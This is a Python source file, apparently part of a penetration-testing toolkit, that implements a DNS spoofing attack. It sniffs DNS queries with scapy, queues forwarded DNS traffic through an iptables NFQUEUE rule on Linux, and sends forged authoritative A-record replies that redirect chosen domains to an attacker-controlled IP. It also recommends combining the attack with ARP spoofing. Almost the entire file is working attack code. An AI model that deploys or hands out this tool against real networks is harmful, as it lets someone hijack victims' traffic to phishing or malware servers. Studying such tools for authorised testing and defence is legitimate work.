"""
DNS Spoofing attack implementation.

Intercepts DNS queries and returns forged responses to redirect
victims to attacker-controlled IP addresses.
"""

import platform
import re
import subprocess
from typing import Callable, Optional

from rich.console import Console
from scapy.all import DNS, DNSQR, DNSRR, IP, UDP, sniff, send, conf

from pypathfinder.attacks.base import BaseAttack

console = Console()


class DNSSpoofer(BaseAttack):
    """
    DNS Spoofing attack.
    
    Sniffs for DNS queries and responds with spoofed answers
    to redirect traffic to a specified IP address.
    
    On Linux with iptables/NetfilterQueue, uses packet interception.
    On macOS/other, uses passive sniffing + racing the real DNS response.
    """
    
    name = "DNS Spoofer"
    description = "Redirect DNS queries to attacker-controlled IP"
    
    def __init__(
        self,
        domains: list[str],
        redirect_ip: str,
        interface: str,
        use_regex: bool = False,
        forward_other: bool = True
    ):
        """
        Initialize DNS Spoofer.
        
        Args:
            domains: List of domains to spoof (or regex patterns)
            redirect_ip: IP address to redirect to
            interface: Network interface to use
            use_regex: Treat domains as regex patterns
            forward_other: Forward non-matching DNS queries (Linux only)
        """
        super().__init__(interface)
        self.domains = domains
        self.redirect_ip = redirect_ip
        self.use_regex = use_regex
        self.forward_other = forward_other
        
        # Compile regex patterns if needed
        if use_regex:
            self._patterns = [re.compile(d, re.IGNORECASE) for d in domains]
        else:
            self._patterns = None
        
        # Platform-specific setup
        self._system = platform.system().lower()
        self._nfqueue = None
        self._iptables_set = False
    
    def _matches_domain(self, qname: str) -> bool:
        """Check if a queried domain matches our targets."""
        # Remove trailing dot if present
        qname = qname.rstrip(".").lower()
        
        if self._patterns:
            # Regex matching
            for pattern in self._patterns:
                if pattern.search(qname):
                    return True
        else:
            # Exact/subdomain matching
            for domain in self.domains:
                domain = domain.lower()
                if qname == domain or qname.endswith("." + domain):
                    return True
        
        return False
    
    def _setup(self):
        """Setup DNS interception."""
        if self._system == "linux":
            self._setup_linux()
        else:
            console.print(
                "[yellow]Warning: On macOS/Windows, DNS spoofing works by racing "
                "the real DNS response. For best results, use with ARP spoofing.[/yellow]"
            )
    
    def _setup_linux(self):
        """Setup iptables and NetfilterQueue on Linux."""
        try:
            from netfilterqueue import NetfilterQueue
            
            # Setup iptables rule to queue DNS packets
            console.print("[dim]Setting up iptables rules...[/dim]")
            subprocess.run([
                "iptables", "-I", "FORWARD", "-j", "NFQUEUE", 
                "--queue-num", "0", "-p", "udp", "--dport", "53"
            ], check=True, capture_output=True)
            self._iptables_set = True
            
            # Create NetfilterQueue
            self._nfqueue = NetfilterQueue()
            self._nfqueue.bind(0, self._process_packet_linux)
            
            console.print("[green]NetfilterQueue setup complete[/green]")
            
        except ImportError:
            console.print(
                "[yellow]NetfilterQueue not installed. "
                "Falling back to passive sniffing mode.[/yellow]"
            )
            self._nfqueue = None
        except subprocess.CalledProcessError as e:
            console.print(f"[red]Failed to setup iptables: {e}[/red]")
            self._nfqueue = None
    
    def _process_packet_linux(self, packet):
        """Process packets from NetfilterQueue (Linux)."""
        try:
            scapy_packet = IP(packet.get_payload())
            
            if scapy_packet.haslayer(DNSQR):
                qname = scapy_packet[DNSQR].qname.decode("utf-8")
                
                if self._matches_domain(qname):
                    # Build spoofed response
                    spoofed = self._build_response(scapy_packet)
                    if spoofed:
                        send(spoofed, verbose=False, iface=self.interface)
                        self.stats.packets_sent += 1
                        
                        console.print(
                            f"[green]Spoofed:[/green] {qname.rstrip('.')} → "
                            f"[cyan]{self.redirect_ip}[/cyan]"
                        )
                        
                        # Drop the original packet
                        packet.drop()
                        return
            
            # Accept non-matching packets
            if self.forward_other:
                packet.accept()
            else:
                packet.drop()
                
        except Exception as e:
            self.stats.errors.append(str(e))
            packet.accept()
    
    def _process_packet_sniff(self, packet):
        """Process sniffed DNS packets (macOS/Windows fallback)."""
        try:
            if not packet.haslayer(DNS) or not packet.haslayer(DNSQR):
                return
            
            # Only process queries (not responses)
            if packet[DNS].qr == 1:  # Response
                return
            
            qname = packet[DNSQR].qname.decode("utf-8")
            
            if self._matches_domain(qname):
                # Build and send spoofed response
                spoofed = self._build_response(packet)
                if spoofed:
                    send(spoofed, verbose=False, iface=self.interface)
                    self.stats.packets_sent += 1
                    
                    console.print(
                        f"[green]Spoofed:[/green] {qname.rstrip('.')} → "
                        f"[cyan]{self.redirect_ip}[/cyan]"
                    )
                    
        except Exception as e:
            self.stats.errors.append(str(e))
    
    def _build_response(self, query_packet) -> Optional[IP]:
        """Build a spoofed DNS response packet."""
        try:
            # Extract query info
            dns_layer = query_packet[DNS]
            qname = dns_layer.qd.qname
            
            # Build response
            response = IP(
                dst=query_packet[IP].src,
                src=query_packet[IP].dst
            ) / UDP(
                dport=query_packet[UDP].sport,
                sport=53
            ) / DNS(
                id=dns_layer.id,
                qr=1,  # Response
                aa=1,  # Authoritative
                rd=dns_layer.rd,  # Recursion desired (copy)
                ra=1,  # Recursion available
                qd=dns_layer.qd,
                an=DNSRR(
                    rrname=qname,
                    type="A",
                    ttl=300,
                    rdata=self.redirect_ip
                )
            )
            
            return response
            
        except Exception as e:
            self.stats.errors.append(f"Build response error: {e}")
            return None
    
    def _run(self):
        """Run the DNS spoofing attack."""
        console.print("\n[bold cyan]DNS Spoofing active[/bold cyan]")
        console.print(f"  [dim]Domains:[/dim] {', '.join(self.domains)}")
        console.print(f"  [dim]Redirect to:[/dim] {self.redirect_ip}")
        console.print(f"  [dim]Regex mode:[/dim] {self.use_regex}\n")
        
        if self._nfqueue:
            # Linux mode with NetfilterQueue
            console.print("[dim]Using NetfilterQueue for packet interception[/dim]\n")
            try:
                self._nfqueue.run()
            except Exception as e:
                if self.running:
                    self.stats.errors.append(str(e))
        else:
            # Fallback sniffing mode
            console.print("[dim]Using passive sniffing mode[/dim]\n")
            console.print(
                "[yellow]Note: Combine with ARP spoofing for better results[/yellow]\n"
            )
            
            # Sniff DNS traffic
            sniff(
                iface=self.interface,
                filter="udp port 53",
                prn=self._process_packet_sniff,
                store=False,
                stop_filter=lambda _: not self.running
            )
    
    def _cleanup(self):
        """Cleanup iptables rules and NetfilterQueue."""
        if self._nfqueue:
            try:
                self._nfqueue.unbind()
            except Exception:
                pass
        
        if self._iptables_set:
            console.print("[dim]Removing iptables rules...[/dim]")
            try:
                subprocess.run([
                    "iptables", "-D", "FORWARD", "-j", "NFQUEUE",
                    "--queue-num", "0", "-p", "udp", "--dport", "53"
                ], capture_output=True)
            except Exception as e:
                console.print(f"[yellow]Warning: Could not remove iptables rule: {e}[/yellow]")
